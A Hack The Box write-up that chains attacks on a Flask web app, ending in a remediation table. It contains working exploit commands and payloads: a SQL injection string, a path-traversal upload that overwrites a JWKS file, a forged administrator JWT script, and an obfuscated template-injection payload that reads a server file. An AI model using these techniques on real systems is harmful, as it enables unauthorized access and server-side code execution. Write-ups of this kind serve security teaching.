# HTB — Bobby's Bistro (Medium)

> **Platform:** Hack The Box  
> **Challenge:** Bobby's Bistro  
> **Difficulty:** Medium  
> **Category:** Web  
> **Solved:** 30 December 2026  
> **Instance used during this write-up:** `154.57.164.77:44348`

## Summary

Bobby's Bistro is a Flask application with a chat feature, user profiles, and administrator announcements. The challenge can be solved by chaining several weaknesses:

1. SQL injection in the profile lookup exposes the administrator's user ID.
2. An unrestricted upload filename allows path traversal and arbitrary file writing.
3. The upload path can overwrite the application's public JWKS file.
4. The application trusts that JWKS when validating RS256 JWTs, allowing a forged administrator token signed with an attacker-controlled RSA key.
5. The administrator announcement endpoint passes user-controlled Markdown output into Chameleon's `PageTemplate`, resulting in server-side Python expression evaluation.
6. The template expression reads `/flag.txt`.

**Flag:**

```text
HTB{0c2f5f137242fca4a57fbf107ef16d3e}
```

---

## 1. Reconnaissance

The supplied archive contained a Flask application. The most relevant files were:

- `app.py` — application routes and business logic.
- `auth.py` — JWT key generation and validation.
- `models.py` — SQLAlchemy models.
- `bot.py` — administrator bot behaviour.
- `templates/admin/index.pt` — administrator announcement form.
- `Dockerfile` — container build configuration.

The target was serving plain HTTP on the supplied port. HTTPS returned a TLS version error, so the target base URL was set to:

```bash
export BASE="http://154.57.164.77:44348"
```

The source showed that `/profile` used an unsafe SQL expression:

```python
user_data = (
    db.session.query(User).filter(text("token='{}'".format(token))).all()
)
```

The chat upload code also joined the supplied filename directly to the upload directory:

```python
attachments=UPLOADS_DIR + "/" + file.filename

if file.filename:
    file.save(UPLOADS_DIR + "/" + file.filename)
```

No filename normalization or path containment check was visible.

Finally, the administrator announcement route rendered Markdown output as a Chameleon page template:

```python
content = markdown.markdown(request.form.get("announcement"))

if content:
    for i in '$#{}"_.':
        content = content.replace(i, "")

tpl = PageTemplate(content)
res = tpl.render()
```

This was a potential server-side template injection point.

## 2. Register and log in

Create a normal account and save the authentication cookie:

```bash
USER="munna_$(date +%s)"
PASS="BistroTest_2026"

printf '[+] Username: %s\n' "$USER"

curl -sS -i -c /tmp/bobby.cookies -b /tmp/bobby.cookies \
  "$BASE/register" \
  --data-urlencode "username=$USER" \
  --data-urlencode "password=$PASS"

curl -sS -i -c /tmp/bobby.cookies -b /tmp/bobby.cookies \
  "$BASE/login" \
  --data-urlencode "username=$USER" \
  --data-urlencode "password=$PASS"
```

The login response set an `auth_token` cookie and redirected to `/chat`.

## 3. SQL injection — disclose the administrator user ID

The profile POST handler inserted the supplied `token` directly into a SQL expression. Sending the following value made the WHERE clause true for every row:

```text
' OR 1=1 -- 
```

Run:

```bash
curl -sS -b /tmp/bobby.cookies \
  -X POST "$BASE/profile" \
  --data-urlencode "token=' OR 1=1 -- " \
  -o /tmp/bobby-profile.html

grep -iE 'User ID:|Username:|Role:' /tmp/bobby-profile.html
```

The relevant row from the solved instance was:

```text
User ID: a9ed9e91-fe20-4b7f-bd45-9e37a6f05aee
Username: bobby_1c024004e61620f44221
Role: admin
```

There was also an account named `admin`, but its role was `chatter`. The privileged account was the randomly generated `bobby_...` account.

Save the administrator ID for the JWT step:

```bash
export ADMIN_ID="a9ed9e91-fe20-4b7f-bd45-9e37a6f05aee"
```

> **Instance note:** The administrator username and UUID are generated at application startup. They may be different when a new challenge instance is launched. Re-run the SQL injection and use the ID returned by that instance.

## 4. Confirm arbitrary file write with upload path traversal

The application stored uploaded files using the client-supplied filename. A harmless probe confirmed that `../` components were not removed:

```bash
echo "BISTRO_UPLOAD_TEST" > /tmp/bistro-probe.txt

curl -sS -i -b /tmp/bobby.cookies \
  -F 'message=upload test' \
  -F 'attachment=@/tmp/bistro-probe.txt;filename=../static/bistro-probe.txt' \
  "$BASE/api/chat-messages"
```

The uploaded file was then accessible from the static directory:

```bash
curl -i "$BASE/static/bistro-probe.txt"
```

The response contained:

```text
BISTRO_UPLOAD_TEST
```

This confirmed that the upload path could escape the uploads directory. The same issue could be used to overwrite the application's static JWKS file at:

```text
static/.well-known/jwks.json
```

## 5. Generate an attacker-controlled RSA keypair

The application used RS256 and selected its verification key from the local JWKS file using the JWT `kid` header. Generate a new RSA keypair and a matching JWKS document:

```bash
python3 - <<'PY'
from jwcrypto import jwk
import json
import secrets

key = jwk.JWK.generate(
    kty="RSA",
    size=2048,
    alg="RS256",
    use="sig"
)

kid = secrets.token_hex(16)
key.kid = kid

with open("/tmp/bistro-private.pem", "wb") as f:
    f.write(key.export_to_pem(private_key=True, password=None))

public_key = json.loads(key.export_public())
with open("/tmp/bistro-attacker-jwks.json", "w") as f:
    json.dump({"keys": [public_key]}, f)

with open("/tmp/bistro-kid.txt", "w") as f:
    f.write(kid)

print("[+] Generated attacker RSA keypair")
print("[+] KID:", kid)
print("[+] Public JWKS: /tmp/bistro-attacker-jwks.json")
print("[+] Private key: /tmp/bistro-private.pem")
PY
```

## 6. Forge an administrator JWT

Create a token containing the administrator's `user_id`, signed with the attacker-controlled private key. Its `kid` must match the key in the replacement JWKS:

```bash
python3 - <<'PY'
import jwt

with open("/tmp/bistro-private.pem", "rb") as f:
    private_key = f.read()

with open("/tmp/bistro-kid.txt") as f:
    kid = f.read().strip()

admin_id = "a9ed9e91-fe20-4b7f-bd45-9e37a6f05aee"

token = jwt.encode(
    {"user_id": admin_id},
    private_key,
    algorithm="RS256",
    headers={"kid": kid, "typ": "JWT"}
)

with open("/tmp/bistro-admin.jwt", "w") as f:
    f.write(token)

print("[+] Forged administrator JWT saved to /tmp/bistro-admin.jwt")
PY
```

The forged token was prepared before replacing the JWKS file.

## 7. Overwrite the JWKS file

Use the confirmed path traversal to upload the attacker-controlled JWKS to the application's static JWKS path:

```bash
curl -sS -i -b /tmp/bobby.cookies \
  -F 'message=JWKS replacement test' \
  -F 'attachment=@/tmp/bistro-attacker-jwks.json;filename=../static/.well-known/jwks.json' \
  "$BASE/api/chat-messages"
```

Verify that the public file now contains the attacker's key and matching `kid`:

```bash
curl -sS "$BASE/static/.well-known/jwks.json" | python3 -m json.tool
```

The returned JWKS contained the attacker-generated `kid`. Since `verify_token()` loaded its verification key from this file, the application could now verify the forged token.

## 8. Access the administrator panel

Load the forged token and request the administrator page:

```bash
TOKEN="$(cat /tmp/bistro-admin.jwt)"

curl -sS -i \
  -H "Cookie: auth_token=$TOKEN" \
  "$BASE/admin/announcements"
```

The response was `HTTP/1.1 200 OK` and contained the announcement form. The administrator API also accepted the token:

```bash
curl -sS -i \
  -H "Cookie: auth_token=$TOKEN" \
  "$BASE/api/announcements"
```

This confirmed administrator access.

## 9. Confirm Chameleon SSTI

The announcement route converted Markdown and then passed the result to `PageTemplate`. A harmless Chameleon expression confirmed server-side evaluation:

```bash
PAYLOAD="<div tal:content='python:1+1'>TEST</div>"

curl -sS -i \
  -H "Cookie: auth_token=$TOKEN" \
  --data-urlencode "title=SSTI-Test" \
  --data-urlencode "announcement=$PAYLOAD" \
  "$BASE/api/announcements"
```

Retrieve the announcements page:

```bash
curl -sS \
  -H "Cookie: auth_token=$TOKEN" \
  "$BASE/announcements" -o /tmp/bobby-ssti-test.html
```

The rendered announcement contained:

```html
<div>2</div>
```

This confirmed that the Chameleon Python expression was evaluated on the server.

## 10. Read the flag using the SSTI

The Dockerfile showed that the challenge's `flag.txt` was moved to `/flag.txt` during image build:

```dockerfile
RUN mv flag.txt /flag.txt
```

The sanitizer removed several characters, including dots, underscores, braces, double quotes, and dollar signs. The payload avoided those characters by constructing the file path and method name with `chr()` and using `getattr()`.

Submit the flag-reading announcement:

```bash
PAYLOAD="<div tal:content='python:getattr(open(chr(47)+chr(102)+chr(108)+chr(97)+chr(103)+chr(46)+chr(116)+chr(120)+chr(116)),chr(114)+chr(101)+chr(97)+chr(100))()'>TEST</div>"

curl -sS -i \
  -H "Cookie: auth_token=$TOKEN" \
  --data-urlencode "title=Flag-Read" \
  --data-urlencode "announcement=$PAYLOAD" \
  "$BASE/api/announcements"
```

Fetch the rendered announcements and extract the evaluated `<div>` contents:

```bash
curl -sS \
  -H "Cookie: auth_token=$TOKEN" \
  "$BASE/announcements" -o /tmp/bobby-result.html

python3 - <<'PY'
import html
import re

page = open("/tmp/bobby-result.html", encoding="utf-8").read()

for raw in re.findall(r'data-announcement="([^"]*)"', page, re.S):
    decoded = html.unescape(raw)
    for value in re.findall(r'<div>(.*?)</div>', decoded, re.S):
        if value not in ("TEST", "2"):
            print(value)
PY
```

The flag was returned in the rendered announcement:

```text
HTB{0c2f5f137242fca4a57fbf107ef16d3e}
```

The flag appeared more than once because the announcement endpoint created a separate announcement record for every user in the database.

---

## Vulnerability chain

```text
Normal user registration/login
          |
          v
SQL injection in /profile
          |
          v
Disclose administrator user_id
          |
          v
Path traversal in chat attachment upload
          |
          v
Overwrite static/.well-known/jwks.json
          |
          v
Forge RS256 JWT with administrator user_id
          |
          v
Administrator access
          |
          v
Chameleon SSTI in announcement creation
          |
          v
Read /flag.txt
```

## Root causes and remediation

| Issue | Root cause | Recommended fix |
|---|---|---|
| SQL injection | User input was concatenated into a SQL expression. | Use SQLAlchemy expressions such as `User.token == token`; never build SQL with string formatting. |
| Upload path traversal | The client-controlled filename was appended directly to the upload directory. | Generate server-side filenames, normalize with a safe filename routine, resolve the final path, and verify it remains inside the upload directory. |
| JWKS overwrite | A user-writable upload path could modify the trusted verification-key file. | Keep signing and verification keys outside writable/static upload paths; enforce filesystem permissions and immutable deployment configuration. |
| JWT trust failure | Token verification trusted whichever key appeared in the mutable JWKS file. | Pin trusted keys, protect key distribution, validate expected issuer/audience/algorithm, and rotate keys securely. |
| Chameleon SSTI | User-controlled content was compiled and rendered as a server-side template. | Treat announcements as data, not templates. Use safe Markdown rendering and never pass untrusted input to `PageTemplate`. |

## Final result

**Challenge:** Bobby's Bistro  
**Difficulty:** Medium  
**Result:** Solved  
**Flag:** `HTB{0c2f5f137242fca4a57fbf107ef16d3e}`

---

*This write-up documents the authorized Hack The Box challenge instance used during the solve. The target address, administrator username, administrator UUID, and generated keys are instance-specific and may change after a reset.*
